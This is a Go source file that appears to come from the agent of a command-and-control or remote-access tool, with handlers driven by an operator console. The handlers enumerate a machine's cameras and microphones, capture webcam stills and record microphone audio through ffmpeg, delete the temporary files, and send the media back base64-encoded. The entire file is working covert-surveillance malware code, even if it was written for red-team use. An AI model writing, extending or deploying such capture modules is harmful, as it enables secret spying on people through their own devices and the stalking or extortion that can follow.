//go:build linux || windows || darwin
// +build linux windows darwin

package main

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"runtime"
	"strconv"
	"strings"
	"time"
)

// handleMediaDevices enumerates the capture devices available to the
// collection module. The operator console calls it before webcam/mic so a
// device can be selected by list position rather than guessed by name.
func handleMediaDevices(task Task, res *TaskResult) {
	devices, err := enumerateMediaDevices()
	if err != nil {
		res.Error = "media_devices: " + err.Error()
		return
	}
	raw, err := json.Marshal(devices)
	if err != nil {
		res.Error = "media_devices: " + err.Error()
		return
	}
	res.Output = string(raw)
	res.Type = task.Type
}

// handleWebcam captures a still frame from a selected camera using ffmpeg and
// returns it as a base64 JPEG result. task.Command may be the JSON produced by
// POST /agents/:id/webcam (device_index or device), or a legacy plain device
// hint (e.g. a DirectShow device name).
func handleWebcam(task Task, res *TaskResult) {
	req, _, err := parseMediaCaptureRequest(task.Command)
	if err != nil {
		res.Error = "webcam: " + err.Error()
		return
	}
	if req.Duration != 0 {
		res.Error = "webcam: duration is not a webcam option"
		return
	}
	device, err := resolveMediaDevice("camera", req)
	if err != nil {
		res.Error = "webcam: " + err.Error()
		return
	}
	out, err := os.CreateTemp("", "fc2-webcam-*.jpg")
	if err != nil {
		res.Error = "webcam: temp file: " + err.Error()
		return
	}
	outPath := out.Name()
	out.Close()
	defer os.Remove(outPath)

	args, err := buildMediaFFmpegArgs("camera", runtime.GOOS, device, outPath, 0)
	if err != nil {
		res.Error = "webcam: " + err.Error()
		return
	}
	if Debug {
		fmt.Printf("[*] webcam ffmpeg %s\n", strings.Join(args, " "))
	}
	if err := runMediaFFmpeg(args, "webcam", mediaCameraCaptureTimeout); err != nil {
		res.Error = err.Error()
		return
	}
	data, err := readMediaCaptureFile(outPath)
	if err != nil {
		res.Error = "webcam: " + err.Error()
		return
	}
	res.Output = base64.StdEncoding.EncodeToString(data)
	res.Encoding = "base64"
	res.Filename = "webcam.jpg"
	res.Type = task.Type
}

// handleMic records audio from a selected microphone and returns a base64 WAV.
// task.Command may be the JSON from POST /agents/:id/mic (device_index and
// duration), a legacy duration in seconds, or a legacy plain device hint.
func handleMic(task Task, res *TaskResult) {
	req, err := parseMicCommand(task.Command)
	if err != nil {
		res.Error = "mic: " + err.Error()
		return
	}
	device, err := resolveMediaDevice("microphone", req)
	if err != nil {
		res.Error = "mic: " + err.Error()
		return
	}
	out, err := os.CreateTemp("", "fc2-mic-*.wav")
	if err != nil {
		res.Error = "mic: temp file: " + err.Error()
		return
	}
	outPath := out.Name()
	out.Close()
	defer os.Remove(outPath)

	args, err := buildMediaFFmpegArgs("microphone", runtime.GOOS, device, outPath, req.Duration)
	if err != nil {
		res.Error = "mic: " + err.Error()
		return
	}
	if Debug {
		fmt.Printf("[*] mic ffmpeg %s\n", strings.Join(args, " "))
	}
	timeout := time.Duration(req.Duration+10) * time.Second
	if err := runMediaFFmpeg(args, "mic", timeout); err != nil {
		res.Error = err.Error()
		return
	}
	data, err := readMediaCaptureFile(outPath)
	if err != nil {
		res.Error = "mic: " + err.Error()
		return
	}
	res.Output = base64.StdEncoding.EncodeToString(data)
	res.Encoding = "base64"
	res.Filename = "mic.wav"
	res.Type = task.Type
}

// parseMicCommand normalises the three mic command shapes to one request.
//
//   - structured JSON from POST /agents/:id/mic (device_index and/or duration)
//   - legacy plain "<seconds>" or "<seconds> <device hint>":
//     the old handler passed the whole string as a device name, so "10"
//     became audio=10 and never worked; the number is now the duration
//   - a bare plain device hint (kept for backward compatibility)
//
// duration 0 (absent in JSON) becomes the 5-second default; every duration is
// validated against 1..mediaMaxDurationSeconds before ffmpeg starts.
func parseMicCommand(command string) (mediaCaptureRequest, error) {
	req, _, err := parseMediaCaptureRequest(command)
	if err != nil {
		return req, err
	}
	if req.Duration == 0 {
		req.Duration = mediaDefaultDuration
	}
	if req.Duration < 1 || req.Duration > mediaMaxDurationSeconds {
		return req, fmt.Errorf("duration must be 1-%d seconds", mediaMaxDurationSeconds)
	}
	trimmed := strings.TrimSpace(command)
	if trimmed == "" || strings.HasPrefix(trimmed, "{") {
		return req, nil
	}
	fields := strings.Fields(trimmed)
	if n, convErr := strconv.Atoi(fields[0]); convErr == nil {
		if n < 1 || n > mediaMaxDurationSeconds {
			return req, fmt.Errorf("duration must be 1-%d seconds", mediaMaxDurationSeconds)
		}
		req.Duration = n
		if len(fields) > 1 {
			req.Device = strings.Join(fields[1:], " ")
		}
		return req, nil
	}
	req.Device = trimmed
	return req, nil
}
